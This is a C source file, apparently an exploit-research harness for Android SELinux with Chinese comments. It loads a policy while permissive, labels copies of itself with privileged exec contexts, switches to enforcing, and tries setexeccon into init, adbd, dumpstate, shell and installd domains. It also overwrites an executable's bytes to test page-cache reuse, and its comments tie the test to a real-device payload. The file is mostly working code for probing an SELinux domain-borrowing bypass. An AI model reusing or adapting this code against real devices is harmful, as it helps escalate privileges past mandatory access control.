/* Q15：permissive 阶段建资源 → 切 enforcing → 在 init 域测借域/页缓存。
 * 这正是报告 Q2 的顺序，也是真机 payload 的真实条件（exec 由 init 发起）。 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <unistd.h>
static int cp(const char*a,const char*b){int f=open(a,O_RDONLY);if(f<0)return -1;unlink(b);
 int o=open(b,O_WRONLY|O_CREAT|O_TRUNC,0755);if(o<0){close(f);return -1;}char t[65536];ssize_t n;
 while((n=read(f,t,sizeof t))>0){if(write(o,t,n)!=n)break;}close(f);close(o);return 0;}
static void ctx(const char*g){int f=open("/proc/self/attr/current",O_RDONLY);char b[128]={0};
 if(f>=0){if(read(f,b,127)<1)strcpy(b,"-");close(f);}printf("  %s ctx=%s\n",g,b);}
static int enf(const char*v){int f=open("/sys/fs/selinux/enforce",O_WRONLY);if(f<0)return -1;
 errno=0;ssize_t w=write(f,v,1);int e=errno;close(f);printf("  write enforce=%s -> %zd errno=%d\n",v,w,e);return e;}
static int rd_enf(void){int f=open("/sys/fs/selinux/enforce",O_RDONLY);char c='?';if(f>=0){if(read(f,&c,1)!=1)c='?';close(f);}return c;}
static int runin(const char*p,const char*con){pid_t c=fork();if(c==0){
  int fd=open("/dev/null",O_WRONLY);if(fd>2){dup2(fd,1);dup2(fd,2);}
  char*a[]={p,NULL};char*e[]={NULL};execve(p,a,e);_exit(100+(errno>99?99:errno));}
 int st=0;waitpid(c,&st,0);
 if(WIFEXITED(st))return WEXITSTATUS(st);if(WIFSIGNALED(st))return 200+WTERMSIG(st);return -1;}
static void setcon(const char*c){int f=open("/proc/self/attr/exec",O_WRONLY);if(f<0)return;
 errno=0;ssize_t w=write(f,c,strlen(c));printf("  setexeccon(%-22s)->%zd errno=%d %s\n",c,w,errno,strerror(errno));close(f);}
static void lbl(const char*p,const char*c){errno=0;int r=setxattr(p,"security.selinux",c,strlen(c)+1,0);
 char bk[160]={0};ssize_t g=getxattr(p,"security.selinux",bk,sizeof bk);
 printf("  label %-14s set=%d errno=%d get=%zd[%s]\n",p,r,g>0?'o':errno,g,g>0?bk:"-");}
int main(void){
 mkdir("/proc",0755);mkdir("/sys",0755);mkdir("/sys/fs",0755);mkdir("/sys/fs/selinux",0755);mkdir("/selinux",0755);
 mount("proc","/proc","proc",0,NULL);mount("sysfs","/sys","sysfs",0,NULL);
 mount("selinuxfs","/sys/fs/selinux","selinuxfs",0,NULL);mount("selinuxfs","/selinux","selinuxfs",0,NULL);
 printf("=== Q15 ===\n");
 int fd=open("/sepolicy",O_RDONLY);static char pol[2*1024*1024];ssize_t n=0,r;
 if(fd<0){printf("no policy\n");return 1;}
 while((r=read(fd,pol+n,sizeof pol-n))>0)n+=r;close(fd);
 fd=open("/sys/fs/selinux/load",O_WRONLY);write(fd,pol,n);close(fd);
 printf("[p] loaded, enforce=%c\n",rd_enf());
 /* --- 阶段1：permissive 下建资源（写文件 + 打标签）--- */
 int created=0;
 if(cp("/q15","/as_init")==0){created=1;lbl("/as_init","u:object_r:init_exec:s0");}
 if(cp("/q15","/fake_adbd")==0)lbl("/fake_adbd","u:object_r:adbd_exec:s0");
 if(cp("/q15","/fake_dump")==0)lbl("/fake_dump","u:object_r:dumpstate_exec:s0");
 if(cp("/q15","/pc_test")==0){created+=2;lbl("/pc_test","u:object_r:adbd_exec:s0");}
 printf("[stage1] 文件创建/打标完成 created=%d\n",created);
 /* --- 阶段2：切 enforcing --- */
 enf("1");printf("[stage2] enforce=%c\n",rd_enf());
 /* --- 阶段3：init 视角：先自跳到 init 域 --- */
 if(created){int st=runin("/as_init",NULL);printf("  [hop] exec /as_init -> %d\n",st);}
 /* --- 阶段4：借域执行 + 结果读法 --- */
 const char*tg[]={"u:r:init:s0","u:r:adbd:s0","u:r:dumpstate:s0","u:r:shell:s0","u:r:installd:s0"};
 for(unsigned i=0;i<sizeof tg/sizeof*tg;i++){setcon(tg[i]);
   int st=runin("/fake_dump",NULL);if(st!=0&&st!=200)st=runin("/fake_adbd",NULL);
   printf("    -> exec 结果=%d%s\n",st,(st>=100&&st<200)?" [execve失败]":" [执行了]");
   if(st>=100&&st<200)printf("       errno=%d\n",st-100);}
 /* --- 阶段5：T3 页缓存问题 --- */
 int s1=runin("/pc_test",NULL);
 fd=open("/pc_test",O_WRONLY);errno=0;ssize_t pw=-1;
 if(fd>=0){pw=pwrite(fd,"BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB",46,0x2000);close(fd);}
 int s2=runin("/pc_test",NULL);
 printf("[T3] warm=%d pwrite=%zd errno=%d after=%d -> %s\n",s1,pw,pw<0?errno:0,s2,
   (s1==s2)?"行为一致(倾向 execve 复用页缓存)":"行为改变(倾向 execve 重读块设备)");
 printf("\n=== done ===\n");sync();return 0;}
